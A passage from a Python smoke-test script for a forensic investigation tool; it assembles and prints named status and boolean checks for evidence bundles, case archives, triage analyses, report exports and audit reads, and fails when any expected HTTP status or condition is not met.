            "linux_auth_failure_burst_flagged": linux_auth_failure_burst_flagged,
            "linux_triage_artifact_exists": linux_triage_artifact_exists,
            "linux_triage_audit_present": linux_triage_audit_present,
            "linux_event_timeline_status": linux_event_timeline_status,
            "linux_event_in_timeline": linux_event_in_timeline,
            "linux_event_has_evidence_id": linux_event_has_evidence_id,
            "linux_triage_no_confirmed_fact": linux_triage_no_confirmed_fact,
            "linux_suspicious_is_hypothesis": linux_suspicious_is_hypothesis,
            "linux_triage_no_graph_task_command_side_effect": linux_triage_no_graph_task_command_side_effect,
            "evidence_bundle_status": evidence_bundle_status,
            "evidence_bundle_manifest_json_exists": evidence_bundle_manifest_json_exists,
            "evidence_bundle_manifest_md_exists": evidence_bundle_manifest_md_exists,
            "evidence_bundle_zip_exists": evidence_bundle_zip_exists,
            "evidence_bundle_zip_sha256_len": len(evidence_bundle.get("zip_sha256", "")),
            "evidence_bundle_contains_final_report": evidence_bundle_contains_final_report,
            "evidence_bundle_contains_audit_export": evidence_bundle_contains_audit_export,
            "evidence_bundle_contains_derived_artifact": evidence_bundle_contains_derived_artifact,
            "evidence_bundle_items_have_sha256": evidence_bundle_items_have_sha256,
            "evidence_bundle_manifest_only_raw_evidence": evidence_bundle_manifest_only_raw_evidence,
            "evidence_bundle_rel_under_exports": evidence_bundle_rel_under_exports,
            "evidence_bundle_audit_present": evidence_bundle_audit_present,
            "evidence_bundle_no_credential_leak": evidence_bundle_no_credential_leak,
            "evidence_bundle_no_graph_task_command_side_effect": evidence_bundle_no_graph_task_command_side_effect,
            "evidence_bundle_history_status": evidence_bundle_history_status,
            "evidence_bundle_history_has_export": evidence_bundle_history_has_export,
            "evidence_bundle_history_ready": evidence_bundle_history_ready,
            "evidence_bundle_history_manifest_json_download_status": evidence_bundle_history_manifest_json_download_status,
            "evidence_bundle_history_manifest_md_download_status": evidence_bundle_history_manifest_md_download_status,
            "evidence_bundle_history_zip_download_status": evidence_bundle_history_zip_download_status,
            "evidence_bundle_history_zip_sha256_matches_export": evidence_bundle_history_zip_sha256_matches_export,
            "evidence_bundle_history_manifest_readable": evidence_bundle_history_manifest_readable,
            "evidence_bundle_history_path_bounded": evidence_bundle_history_path_bounded,
            "evidence_bundle_history_no_side_effect": evidence_bundle_history_no_side_effect,
            "investigation_handoff_source_evidence_status": investigation_handoff_source_evidence_status,
            "investigation_handoff_source_commands_status": investigation_handoff_source_commands_status,
            "investigation_handoff_export_status": investigation_handoff_export_status,
            "investigation_handoff_schema_v1": investigation_handoff_schema_v1,
            "investigation_handoff_export_audit_present": investigation_handoff_export_audit_present,
            "investigation_handoff_history_status": investigation_handoff_history_status,
            "investigation_handoff_history_ready": investigation_handoff_history_ready,
            "investigation_handoff_continuation_readiness_review_required": investigation_handoff_continuation_readiness_review_required,
            "investigation_handoff_history_path_bounded": investigation_handoff_history_path_bounded,
            "investigation_handoff_download_status": investigation_handoff_download_status,
            "investigation_handoff_download_sha256_matches_export": investigation_handoff_download_sha256_matches_export,
            "investigation_handoff_fixed_seven_members": investigation_handoff_fixed_seven_members,
            "investigation_handoff_component_hashes_valid": investigation_handoff_component_hashes_valid,
            "investigation_handoff_contains_complete_case_archive": investigation_handoff_contains_complete_case_archive,
            "investigation_handoff_same_home_conflict_status": investigation_handoff_same_home_conflict_status,
            "investigation_handoff_secondary_restore_status": investigation_handoff_restore_status,
            "investigation_handoff_secondary_case_read_status": investigation_handoff_restored_case_status,
            "investigation_handoff_secondary_evidence_read_status": investigation_handoff_restored_evidence_status,
            "investigation_handoff_secondary_commands_read_status": investigation_handoff_restored_commands_status,
            "investigation_handoff_secondary_audit_read_status": investigation_handoff_restored_audit_status,
            "investigation_handoff_restored_evidence_bytes_exact": investigation_handoff_restored_evidence_bytes_exact,
            "investigation_handoff_restored_command_output_exact": investigation_handoff_restored_command_output_exact,
            "investigation_handoff_restored_paths_rewritten": investigation_handoff_restored_paths_rewritten,
            "investigation_handoff_restored_audit_authority_valid": investigation_handoff_restored_audit_authority_valid,
            "investigation_handoff_restore_case_removed_before_archive": investigation_handoff_restore_case_removed_before_archive,
            "investigation_handoff_no_llm_or_command_execution": investigation_handoff_no_llm_or_command_execution,
            "case_archive_export_status": case_archive_export_status,
            "case_archive_manifest_json_exists": case_archive_manifest_json_exists,
            "case_archive_manifest_md_exists": case_archive_manifest_md_exists,
            "case_archive_zip_exists": case_archive_zip_exists,
            "case_archive_zip_sha256_len": len(str(case_archive.get("zip_sha256", ""))),
            "case_archive_contains_case_db": case_archive_contains_case_db,
            "case_archive_contains_raw_evidence": case_archive_contains_raw_evidence,
            "case_archive_contains_command_output": case_archive_contains_command_output,
            "case_archive_no_config_or_env": case_archive_no_config_or_env,
            "case_archive_audit_present": case_archive_audit_present,
            "case_archive_conflict_status": case_archive_conflict_status,
            "case_restore_status": case_restore_status,
            "case_restore_read_status": restored_case_read_status,
            "case_restore_paths_recomputed": case_restore_paths_recomputed,
            "case_restore_evidence_chain_intact": case_restore_evidence_chain_intact,
            "case_restore_command_outputs_readable": case_restore_command_outputs_readable,
            "case_restore_audit_present": case_restore_audit_present,
            "case_archive_no_llm_call": case_archive_no_llm_call,
            "case_archive_no_command_execution": case_archive_no_command_execution,
            "case_archive_no_graph_task_command_side_effect": case_archive_no_graph_task_command_side_effect,
            "case_archive_list_status": case_archive_list_status,
            "case_archive_list_has_entry": case_archive_list_has_entry,
            "case_archive_list_sha256_present": case_archive_list_sha256_present,
            "case_archive_list_file_count_present": case_archive_list_file_count_present,
            "case_archive_list_manifest_json_download_status": case_archive_list_manifest_json_download_status,
            "case_archive_list_manifest_md_download_status": case_archive_list_manifest_md_download_status,
            "case_archive_list_zip_download_status": case_archive_list_zip_download_status,
            "case_archive_list_zip_sha256_matches_export": case_archive_list_zip_sha256_matches_export,
            "case_archive_list_manifest_readable": case_archive_list_manifest_readable,
            "case_archive_list_no_side_effect": case_archive_list_no_side_effect,
            "case_archive_list_path_bounded": case_archive_list_path_bounded,
            "investigation_review_status": investigation_review_status,
            "investigation_review_json_exists": investigation_review_json_exists,
            "investigation_review_md_exists": investigation_review_md_exists,
            "investigation_review_has_graph_path": investigation_review_has_graph_path,
            "investigation_review_has_timeline": investigation_review_has_timeline,
            "investigation_review_confirmed_hypothesis_separated": investigation_review_confirmed_hypothesis_separated,
            "investigation_review_items_have_evidence_id": investigation_review_items_have_evidence_id,
            "investigation_review_no_image_render": investigation_review_no_image_render,
            "investigation_review_no_credential_leak": investigation_review_no_credential_leak,
            "investigation_review_advisory_not_confirmed": investigation_review_advisory_not_confirmed,
            "investigation_review_audit_present": investigation_review_audit_present,
            "investigation_review_no_graph_task_command_side_effect": investigation_review_no_graph_task_command_side_effect,
            "investigation_review_consumer_status": investigation_review_consumer_status,
            "investigation_review_consumer_projection_valid": investigation_review_consumer_projection_valid,
            "investigation_review_consumer_artifacts_revalidated": investigation_review_consumer_artifacts_revalidated,
            "investigation_review_consumer_no_raw_or_secret": investigation_review_consumer_no_raw_or_secret,
            "investigation_review_consumer_read_only": investigation_review_consumer_read_only,
            "quick_triage_status": quick_triage_status,
            "quick_triage_result_status": quick_triage["status"],
            "quick_triage_step_count": len(quick_triage["steps"]),
            "quick_triage_manifest_evidence_id": quick_triage["manifest_evidence_id"],
            "quick_triage_manifest_exists": quick_triage_manifest_path.is_file(),
            "quick_triage_progress_note_has_evidence": "EV-" in quick_triage["progress_note"],
            "quick_triage_completed_task_count": len(quick_triage["completed_task_ids"]),
            "persistence_preview_status": persistence_preview_status,
            "persistence_commit_status": persistence_commit_status,
            "persistence_repeat_status": persistence_repeat_status,
            "persistence_traceability_status": persistence_traceability_status,
            "persistence_preview_match_count": len(persistence_preview["matches"]),
            "persistence_preview_hypothesis_count": len(
                persistence_preview["hypotheses"]
            ),
            "persistence_preview_blocker_count": len(persistence_preview["blockers"]),
            "persistence_commit_committed": persistence_commit["committed"],
            "persistence_created_edge_count": len(
                persistence_commit["created_edge_ids"]
            ),
            "persistence_edges_read_count": len(persistence_edge_ids),
            "persistence_edges_have_evidence": persistence_edges_have_evidence,
            "persistence_expected_edges_present": persistence_expected_edges_present,
            "persistence_repeat_graph_stable": persistence_repeat_graph_stable,
            "persistence_heuristic_not_confirmed": persistence_heuristic_not_confirmed,
            "persistence_traceability_supporting_evidence_count": len(
                persistence_traceability_supporting_evidence
            ),
            "triage_correlation_status": triage_correlation_status,
            "triage_correlation_graph_status": triage_correlation_graph_status,
            "triage_correlation_repeat_status": triage_correlation_repeat_status,
            "triage_correlation_committed": triage_correlation["committed"],
            "triage_correlation_match_count": len(triage_correlation["matches"]),
            "triage_correlation_created_edge_count": len(
                triage_correlation["created_edge_ids"]
            ),
            "triage_correlation_repeat_edge_count": len(
                triage_correlation_repeat["created_edge_ids"]
            ),
            "triage_correlation_edges_after_first_count": len(
                correlation_edge_ids_after_first
            ),
            "triage_correlation_edges_read_count": len(correlation_edge_ids),
            "triage_correlation_edges_have_evidence": correlation_edges_have_evidence,
            "triage_correlation_expected_edges_present": triage_correlation_expected_edges_present,
            "triage_correlation_repeat_graph_stable": triage_correlation_repeat_graph_stable,
            "traceability_status": traceability_status,
            "traceability_repeat_status": traceability_repeat_status,
            "traceability_anchor_id": traceability_anchor_id,
            "traceability_supporting_evidence_count": len(
                traceability_supporting_evidence
            ),
            "traceability_confirmed_fact_count": len(traceability_confirmed_facts),
            "traceability_hypotheses_count": len(traceability_hypotheses),
            "traceability_supporting_evidence_complete": traceability_supporting_evidence_complete,
            "traceability_key_counts_stable": traceability_key_counts_stable,
            "timeline_status": timeline_status,
            "timeline_repeat_status": timeline_repeat_status,
            "timeline_event_count": len(timeline_events),
            "timeline_sorted": timeline_sorted,
            "timeline_has_persistence_commit": timeline_has_persistence_commit,
            "timeline_has_triage_correlation_commit": timeline_has_triage_correlation_commit,
            "timeline_has_evidence_refs": timeline_has_evidence_refs,
            "timeline_repeat_count_stable": timeline_repeat_count_stable,
            "final_draft_status": final_draft_status,
            "final_draft_rel_path": final_draft["rel_path"],
            "final_draft_exists": final_draft_exists,
            "final_draft_rel_path_under_reports": final_draft_rel_path_under_reports,
            "final_draft_has_sections": final_draft_has_sections,
            "final_draft_confirmed_has_evidence": final_draft_confirmed_has_evidence,
            "final_draft_finance_updater_not_confirmed": final_draft_finance_updater_not_confirmed,
            "final_draft_audit_present": final_draft_audit_present,
            "report_polish_full_status": report_polish_full_status,
            "report_polish_brief_status": report_polish_brief_status,
            "report_polish_schema_version": report_polish_schema_version,
            "report_polish_report_id_present": report_polish_report_id_present,
            "report_polish_variant_full": report_polish_variant_full,
            "report_polish_variant_brief": report_polish_variant_brief,
            "report_polish_brief_shorter": report_polish_brief_shorter,
            "report_polish_front_matter_present": report_polish_front_matter_present,
            "report_response_guidance_section_present": "## Response Guidance / 处置建议"
            in final_draft_markdown,
            "report_response_guidance_projection_shared": final_draft_response_guidance_shared,
            "report_polish_evidence_appendix_structured": report_polish_evidence_appendix_structured,
            "report_polish_confirmed_evidence_gated": report_polish_confirmed_evidence_gated,
            "report_polish_hypotheses_not_confirmed": report_polish_hypotheses_not_confirmed,
            "report_polish_docx_variant_status": report_polish_docx_variant_status,
            "report_polish_pdf_variant_status": report_polish_pdf_variant_status,
            "report_polish_audit_variant_present": report_polish_audit_variant_present,
            "report_polish_no_image_render": report_polish_no_image_render,
            "report_polish_no_llm_call": report_polish_no_llm_call,
            "report_polish_no_credential_leak": report_polish_no_credential_leak,
            "final_draft_docx_status": final_draft_docx_status,
            "final_draft_docx_rel_path": final_draft_docx["rel_path"],
            "final_draft_docx_exists": final_draft_docx_exists,
            "final_draft_docx_rel_path_under_reports": final_draft_docx_rel_path_under_reports,
            "final_draft_docx_sha256_len": len(final_draft_docx["sha256"]),
            "final_draft_docx_has_evidence_reference": final_draft_docx_has_evidence_reference,
            "final_draft_docx_has_required_ooxml": final_draft_docx_has_required_ooxml,
            "final_draft_docx_audit_present": final_draft_docx_audit_present,
            "final_draft_pdf_status": final_draft_pdf_status,
            "final_draft_pdf_rel_path": final_draft_pdf["rel_path"],
            "final_draft_pdf_exists": final_draft_pdf_exists,
            "final_draft_pdf_rel_path_under_reports": final_draft_pdf_rel_path_under_reports,
            "final_draft_pdf_sha256_len": len(final_draft_pdf["sha256"]),
            "final_draft_pdf_has_pdf_magic": final_draft_pdf_has_pdf_magic,
            "final_draft_pdf_has_evidence_reference": final_draft_pdf_has_evidence_reference,
            "final_draft_pdf_audit_present": final_draft_pdf_audit_present,
            "final_report_delivery_status": final_delivery_status,
            "final_report_delivery_schema": final_delivery.get("schema_version", ""),
            "final_report_delivery_current_authority_digest": final_delivery_authority_digest,
            "final_report_delivery_verified_artifact_count": len(
                final_delivery_verified_artifacts
            ),
            "final_report_delivery_contract_valid": final_delivery_contract_valid,
            "final_report_delivery_download_count": len(final_delivery_downloads),
            "final_report_delivery_download_bytes_hash_parity": final_delivery_download_bytes_hash_parity,
            "final_report_delivery_verified_only_rejection_status": final_delivery_invalid_download_status,
            "final_report_delivery_no_raw_path_secret": final_delivery_no_raw_path_secret,
            "final_report_delivery_no_side_effect": final_delivery_no_side_effect,
            "audit_export_status": audit_export_status,
            "audit_export_count": audit_export["count"],
            "audit_export_json_exists": audit_export_json_exists,
            "audit_export_md_exists": audit_export_md_exists,
            "audit_export_json_rel_path_under_exports": audit_export_json_rel_path_under_exports,
            "audit_export_md_rel_path_under_exports": audit_export_md_rel_path_under_exports,
            "audit_export_json_count_matches": audit_export_json_count_matches,
            "audit_export_json_excludes_self": audit_export_json_excludes_self,
            "audit_export_audit_present": audit_export_audit_present,
            "command_status": command_status,
            "command_exit_code": command["exit_code"],
            "command_evidence_id": command["evidence_id"],
            "command_stdout_rel_path": command["stdout_rel_path"],
            "command_stderr_rel_path": command["stderr_rel_path"],
            "command_evidence_rel_path": command["evidence_rel_path"],
            "command_abs_paths_exist": all(path.is_file() for path in command_paths),
            "command_abs_paths_under_cases": command_abs_paths_under_cases,
            "command_rel_paths_under_cases": command_rel_paths_under_cases,
            "artifact_view_status": artifact_view_status,
            "artifact_view_stderr_status": artifact_stderr_status,
            "artifact_view_command_evidence_status": artifact_command_evidence_status,
            "artifact_view_evidence_status": artifact_evidence_status,
            "artifact_view_binary_status": artifact_binary_status,
            "artifact_view_path_traversal_status": artifact_traversal_status,
            "artifact_view_command_stdout_readable": artifact_view_command_stdout_readable,
            "artifact_view_command_stderr_readable": artifact_view_command_stderr_readable,
            "artifact_view_command_evidence_readable": artifact_view_command_evidence_readable,
            "artifact_view_evidence_readable": artifact_view_evidence_readable,
            "artifact_view_bounded_offset_works": artifact_view_bounded_offset_works,
            "artifact_view_path_traversal_rejected": artifact_view_path_traversal_rejected,
            "artifact_view_binary_returns_metadata": artifact_view_binary_returns_metadata,
            "artifact_view_no_side_effect": artifact_view_no_side_effect,
            "case_read_status": case_read_status,
            "case_read_id": case_read["case_id"],
            "case_status_status": case_status_status,
            "case_status_evidence_count": case_status["summary_counts"]["evidence"],
            "case_status_task_count": case_status["summary_counts"]["tasks"],
            "case_status_command_count": case_status["summary_counts"]["commands"],
            "case_status_progress_note_has_evidence": "EV-" in case_status["progress_note_markdown"],
            "case_status_task_group_count": len(case_status["task_groups"]),
            "graph_read_status": graph_read_status,
            "graph_read_nodes": len(graph_read["nodes"]),
            "graph_read_edges": len(graph_read["edges"]),
            "evidence_read_status": evidence_read_status,
            "evidence_read_count": len(evidence_read["evidence"]),
            "tasks_read_status": tasks_read_status,
            "tasks_read_count": len(tasks_read["tasks"]),
            "commands_read_status": commands_read_status,
            "commands_read_count": len(commands_read["commands"]),
            "commands_read_contains_smoke_command": command_id in commands_read_ids,
            "audit_read_status": audit_read_status,
            "audit_read_count": len(audit_read["audit_events"]),
        }
        if manifest_info["manifest_error"]:
            checks["manifest_error"] = manifest_info["manifest_error"]

        for key, value in checks.items():
            print(f"{key}={value}")

        if (
            health_status != 200
            or root_status != 200
            or settings_status != 200
            or scenario_status != 200
            or scenario_detail_status != 200
            or scenario_verify_status != 200
            or trace003_scenario_detail_status != 200
            or trace003_verify_status != 200
            or human_field_detail_status != 200
            or human_field_verify_status != 200
            or active_case_status != 200
            or active_case_readback_status != 200
            or case_create_conflict_status != 409
            or case_bootstrap_pending_status != 200
            or case_bootstrap_complete_status != 200
            or case_bootstrap_replay_status != 200
            or case_bootstrap_readback_status != 200
            or evidence_search_status != 200
            or evidence_search_repeat_status != 200
            or evidence_search_metadata_status != 200
            or evidence_pack_retrieve_status != 200
            or evidence_pack_repeat_status != 200
            or evidence_pack_secret_status != 200
            or evidence_pack_pre_graph_status != 200
            or evidence_pack_pre_tasks_status != 200
            or evidence_pack_pre_audit_status != 200
            or evidence_pack_post_graph_status != 200
            or evidence_pack_post_tasks_status != 200
            or evidence_pack_post_audit_status != 200
            or nat_trace_status != 200
            or runtime_nat_trace_analyze_status != "completed"
            or runtime_nat_trace_analyze_match_count != 1
            or not runtime_nat_trace_analyze_has_expected_host
            or not runtime_nat_trace_analyze_no_raw_rows
            or not runtime_nat_trace_analyze_read_only
            or runtime_triage_correlation_analyze_status != "completed"
            or runtime_triage_correlation_analyze_match_count < 1
            or not runtime_triage_correlation_analyze_has_expected_process
            or not runtime_triage_correlation_analyze_no_raw_rows
            or not runtime_triage_correlation_analyze_read_only
            or not runtime_tool_boundary_exact_42
            or runtime_pcap_analyze_status != "completed"
            or runtime_pcap_analyze_match_count != 1
            or not runtime_pcap_analyze_expected_hit
            or not runtime_pcap_analyze_coverage_no_hit
            or not runtime_pcap_analyze_no_raw_payload
            or not runtime_pcap_analyze_read_only
            or runtime_pcap_protocol_analyze_status != "blocked"
            or not runtime_pcap_protocol_pack_missing_blocked
            or not runtime_pcap_protocol_missing_not_zero_hit
            or not runtime_pcap_protocol_missing_advisory_no_fact
            or not runtime_pcap_protocol_missing_no_raw
            or not runtime_pcap_protocol_missing_side_effect_contract
            or runtime_dns_log_analyze_status != "completed"
            or runtime_dns_log_analyze_parsed_count != 3
            or not runtime_dns_log_analyze_hint_matches
            or not runtime_dns_log_analyze_nxdomain
            or not runtime_dns_log_analyze_coverage_complete
            or not runtime_dns_log_analyze_no_raw
            or not runtime_dns_log_analyze_no_verdict
            or not runtime_dns_log_analyze_read_only
            or runtime_file_sample_analyze_status != "completed"
            or not runtime_file_sample_analyze_hash_valid
            or not runtime_file_sample_analyze_pe_valid
            or not runtime_file_sample_analyze_linkage_valid
            or not runtime_file_sample_analyze_ioc_candidate
            or not runtime_file_sample_analyze_no_raw_payload
            or not runtime_file_sample_analyze_no_verdict
            or not runtime_file_sample_analyze_read_only
            or not runtime_safe_archive_import_binary_safe
            or runtime_safe_archive_inventory_status != "completed"
            or not runtime_safe_archive_inventory_expected_metadata
            or not runtime_safe_archive_inventory_local_headers_valid
            or not runtime_safe_archive_inventory_blocked
            or not runtime_safe_archive_inventory_no_raw_member
            or not runtime_safe_archive_inventory_no_verdict
            or not runtime_safe_archive_inventory_read_only
            or runtime_web_log_analyze_status != "completed"
            or not runtime_web_log_analyze_suspicious_uri
            or not runtime_web_log_analyze_auth_burst
            or not runtime_web_log_analyze_correlation
            or not runtime_web_log_analyze_has_evidence_anchors
            or not runtime_web_log_analyze_no_raw_events
            or not runtime_web_log_analyze_read_only
            or runtime_linux_triage_analyze_status != "completed"
            or not runtime_linux_triage_analyze_process
            or not runtime_linux_triage_analyze_network
            or not runtime_linux_triage_analyze_persistence
            or not runtime_linux_triage_analyze_auth_burst
            or not runtime_linux_triage_analyze_hypothesis
            or not runtime_linux_triage_analyze_has_evidence_anchors
            or not runtime_linux_triage_analyze_no_raw_observations
            or not runtime_linux_triage_analyze_read_only
            or runtime_persistence_analyze_status != "completed"
            or not runtime_persistence_analyze_ioc_match
            or not runtime_persistence_analyze_process_match
            or not runtime_persistence_analyze_hypothesis
            or not runtime_persistence_analyze_has_evidence_anchors
            or not runtime_persistence_analyze_no_raw_records
            or not runtime_persistence_analyze_graph_not_authority
            or not runtime_persistence_analyze_command_outputs_not_consumed
            or not runtime_persistence_analyze_read_only
            or runtime_windows_event_analyze_status != "completed"
            or not runtime_windows_event_analyze_query_match
            or not runtime_windows_event_analyze_auth_failure
            or not runtime_windows_event_analyze_process_creation
            or not runtime_windows_event_analyze_structured_authentication
            or not runtime_windows_event_authentication_status_semantics
            or not runtime_windows_event_failure_then_success_v5
            or not runtime_windows_event_analyze_has_evidence_anchors
            or not runtime_windows_event_analyze_no_raw_events
            or not runtime_windows_event_analyze_message_not_parsed
            or not runtime_windows_event_analyze_no_authentication_material
            or not runtime_windows_event_analyze_native_evtx_not_consumed
            or not runtime_windows_event_analyze_derived_not_authority
            or not runtime_windows_event_analyze_read_only
            or log_import_status != 200
            or upload_import_status != 200
            or bundle_import_status != 200
            or mapping_import_status != 200
            or mapping_schema_status != 200
            or builtin_mapping_template_status != 200
            or builtin_mapping_template_prefill_preview_status != 200
            or mapping_preview_status != 200
            or mapping_apply_status != 200
            or mapping_wizard_import_status != 200
            or mapping_wizard_transform_preview_status != 200
            or mapping_wizard_apply_status != 200
            or mapping_wizard_pre_graph_status != 200
            or mapping_wizard_pre_tasks_status != 200
            or mapping_wizard_pre_commands_status != 200
            or mapping_wizard_post_graph_status != 200
            or mapping_wizard_post_tasks_status != 200
            or mapping_wizard_post_commands_status != 200
            or mapping_template_save_status != 200
            or mapping_template_list_status != 200
            or mapping_template_get_status != 200
            or nat_trace_after_import_status != 200
            or nat_trace_mapped_status != 200
            or event_import_status != 200
            or event_parse_status != 200
            or (evtx_smoke_required and evtx_import_status != 200)
            or (evtx_smoke_required and evtx_parse_status != 200)
            or recommendations_status != 200
            or task_create_status != 200
            or task_transition_status != 200
            or progress_artifact_status != 200
            or loop_status != 200
            or ai_context_list_status != 200
            or ai_context_read_status != 200
            or ai_context_pre_graph_status != 200
            or ai_context_pre_tasks_status != 200
            or ai_context_post_graph_status != 200
            or ai_context_post_tasks_status != 200
            or mission_status != 200
            or findings_status != 200
            or response_guidance_status != 200
            or not response_guidance_contract_valid
            or not response_guidance_items_advisory_not_executed
            or not response_guidance_read_only
            or not response_guidance_no_raw_or_path_marker
            or final_draft_status != 200
            or final_delivery_status != 200
            or not final_delivery_contract_valid
            or not final_delivery_download_bytes_hash_parity
            or final_delivery_invalid_download_status != 404
            or not final_delivery_no_raw_path_secret
            or not final_delivery_no_side_effect
            or notebook_status != 200
            or notebook_pre_graph_status != 200
            or notebook_pre_tasks_status != 200
            or notebook_pre_audit_status != 200
            or notebook_post_graph_status != 200
            or notebook_post_tasks_status != 200
            or notebook_post_audit_status != 200
            or agent_chat_pre_commands_status != 200
            or agent_chat_status not in {200, 202}
            or staged_attachment_status != 200
            or staged_attachment_list_status != 200
            or request_pack_status != 200
            or request_pack_pre_graph_status != 200
            or request_pack_pre_tasks_status != 200
            or request_pack_pre_commands_status != 200
            or request_pack_post_graph_status != 200
            or request_pack_post_tasks_status != 200
            or request_pack_post_commands_status != 200
            or reply_import_status != 200
            or blocker_pre_tasks_status != 200
            or blocker_pre_graph_status != 200
            or blocker_pre_commands_status != 200
            or blocker_link_status != 200
            or blocker_post_link_tasks_status != 200
            or blocker_post_link_graph_status != 200
            or blocker_post_link_commands_status != 200
            or blocker_resume_status != 200
            or blocker_status_after_resume_status != 200
            or web_log_import_status != 200
            or auth_log_import_status != 200
            or web_log_analysis_pre_graph_status != 200
            or web_log_analysis_pre_tasks_status != 200
            or web_log_analysis_pre_commands_status != 200
            or web_log_analysis_preview_status != 200
            or web_log_analysis_commit_status != 200
            or web_event_timeline_status != 200
            or web_log_analysis_post_graph_status != 200
            or web_log_analysis_post_tasks_status != 200
            or web_log_analysis_post_commands_status != 200
            or linux_process_import_status != 200
            or linux_network_import_status != 200
            or linux_cron_import_status != 200
            or linux_systemd_import_status != 200
            or linux_triage_pre_graph_status != 200
            or linux_triage_pre_tasks_status != 200
            or linux_triage_pre_commands_status != 200
            or linux_triage_preview_status != 200
            or linux_triage_commit_status != 200
            or linux_event_timeline_status != 200
            or linux_triage_post_graph_status != 200
            or linux_triage_post_tasks_status != 200
            or linux_triage_post_commands_status != 200
            or quick_triage_status != 200
            or persistence_preview_status != 200
            or persistence_commit_status != 200
            or persistence_repeat_status != 200
            or persistence_traceability_status != 200
            or triage_correlation_status != 200
            or triage_correlation_graph_status != 200
            or triage_correlation_repeat_status != 200
            or traceability_status != 200
            or traceability_repeat_status != 200
            or timeline_status != 200
            or timeline_repeat_status != 200
            or final_draft_brief_status != 200
            or final_draft_docx_status != 200
            or final_draft_docx_brief_status != 200
            or final_draft_pdf_status != 200
            or final_draft_pdf_brief_status != 200
            or not final_draft_response_guidance_shared
            or "## Response Guidance / 处置建议" not in final_draft_markdown
            or audit_export_status != 200
            or command_status != 200
            or evidence_bundle_history_status != 200
            or evidence_bundle_history_manifest_json_download_status != 200
            or evidence_bundle_history_manifest_md_download_status != 200
            or evidence_bundle_history_zip_download_status != 200
            or investigation_handoff_source_evidence_status != 200
            or investigation_handoff_source_commands_status != 200
            or investigation_handoff_export_status != 200
            or investigation_handoff_history_status != 200
            or investigation_handoff_download_status != 200
            or investigation_handoff_same_home_conflict_status != 409
            or investigation_handoff_restore_status != 200
            or investigation_handoff_restored_case_status != 200
            or investigation_handoff_restored_evidence_status != 200
            or investigation_handoff_restored_commands_status != 200
            or investigation_handoff_restored_audit_status != 200
            or case_archive_export_status != 200
            or case_archive_conflict_status != 409
            or readiness_status != 200
            or case_archive_list_status != 200
            or case_archive_list_manifest_json_download_status != 200
            or case_archive_list_manifest_md_download_status != 200
            or case_archive_list_zip_download_status != 200
            or case_restore_status != 200
            or restored_case_read_status != 200
            or restored_evidence_read_status != 200
            or restored_commands_read_status != 200
            or restored_audit_read_status != 200
            or artifact_view_status != 200
            or artifact_stderr_status != 200
            or artifact_command_evidence_status != 200
            or artifact_evidence_status != 200
            or artifact_bounded_first_status != 200
            or artifact_bounded_second_status != 200
            or artifact_binary_status != 200
            or artifact_traversal_status != 400
            or artifact_pre_graph_status != 200
            or artifact_pre_tasks_status != 200
            or artifact_pre_audit_status != 200
            or artifact_post_graph_status != 200
            or artifact_post_tasks_status != 200
            or artifact_post_audit_status != 200
            or case_read_status != 200
            or case_status_status != 200
            or graph_read_status != 200
            or evidence_read_status != 200
            or tasks_read_status != 200
            or commands_read_status != 200
            or audit_read_status != 200
        ):
            return 1
        if (
            not checks["root_has_html"]
            or not tshark_source_only_support_files_present
            or not tshark_source_only_pack_binary_absent
            or not registry_source_only_support_files_present
            or not registry_source_only_pack_absent
            or not yara_x_source_only_support_files_present
            or not yara_x_source_only_pack_absent
            or not settings_home_matches
            or not settings_cases_root_matches
            or not active_case_persisted
            or not runtime_settings_file_exists
            or not runtime_settings_file_matches
            or not case_create_conflict_safe
            or not case_bootstrap_pending_valid
            or not case_bootstrap_complete_valid
            or not case_bootstrap_replay_exact
            or not case_bootstrap_readback_valid
            or not case_bootstrap_no_secret_leak
            or not readiness_overall_status_present
            or not readiness_runtime_kind_present
            or (
                args.require_embedded_runtime
                and not readiness_runtime_is_embedded
            )
            or not readiness_manifest_status_present
            or not readiness_manifest_verified
            or not readiness_traceusb_home_present
            or not readiness_cases_root_present
            or not readiness_minimax_configured_bool_only
            or not readiness_port_health_present
            or not readiness_operator_guidance_present
            or not readiness_operator_guidance_has_handoff
            or not readiness_operator_guidance_no_key_leak
            or not readiness_no_key_leak
            or not readiness_no_side_effect
            or not readiness_tshark_protocol_contract_valid
            or not readiness_tshark_protocol_source_only_missing
            or not readiness_tshark_protocol_sanitized
            or not readiness_registry_hive_contract_valid
            or not readiness_registry_hive_source_only_missing
            or not readiness_registry_hive_sanitized
            or not readiness_yara_x_contract_valid
            or not readiness_yara_x_source_only_missing
            or not readiness_yara_x_sanitized
            or waiting_customer < 1
            or len(evidence_search_raw_matches) < 1
            or not evidence_search_metadata_has_match
            or not evidence_search_key_counts_stable
            or "evidence_skipped" not in evidence_search["scan_summary"]
            or "truncated" not in evidence_search
            or not evidence_pack_has_evidence_ref
            or not evidence_pack_bounded
            or not evidence_pack_no_credential_leak
            or not evidence_pack_advisory_not_confirmed
            or not evidence_pack_deterministic
            or not evidence_pack_no_side_effect
            or not evidence_pack_ai_recommendations_injected
            or not evidence_pack_direct_command_injected
            or not agent_chat_turn_id_present
            or not agent_chat_plan_present
            or agent_chat_tool_call_count < (1 if agent_chat_runtime["async"] else 2)
            or (not agent_chat_runtime["async"] and not agent_chat_scenario_load_called)
            or (not agent_chat_runtime["async"] and not agent_chat_notebook_summary_called)
            or not agent_chat_evidence_refs_contract_valid
            or not agent_chat_artifact_refs_bounded
            or not agent_chat_advisory_not_confirmed
            or not agent_chat_graph_hypothesis_refs_valid
            or not agent_chat_case_evidence_bundle_contract_valid
            or not agent_chat_no_key_leak
            or not agent_chat_no_command_execution
            or not agent_chat_audit_present
            or not agent_chat_runtime_contract_valid
            or not agent_run_history_schema_valid
            or not agent_run_history_current_visible
            or not agent_run_history_terminal_result_available
            or not agent_run_history_no_key_leak
            or not agent_run_history_no_side_effect
            or not mission_contract_valid
            or not mission_notebook_projection_consistent
            or not findings_contract_valid
            or not findings.get("case_id") == args.case_id
            or not findings_read_only
            or dossier_status != 200
            or not dossier_contract_valid
            or not dossier.get("case_id") == args.case_id
            or not dossier_read_only
            or not dossier_claim_authority_consistent
            or not dossier_cancel_boundary
            or not dossier_handoff_readiness_3state
            or not dossier_delivery_readiness_contract
            or not dossier_delivery_no_raw_path_secret
            or not dossier_no_llm_or_command
            or not notebook_no_side_effect_on_read
            or not staged_attachment_api_contract_valid
            or not scenario_detail_expected_ambiguous_blocker
            or scenario_verify.get("status") != "passed"
            or not scenario_verify.get("no_confirmed_downstream_host_edge")
            or not scenario_verify.get("cleanup_completed")
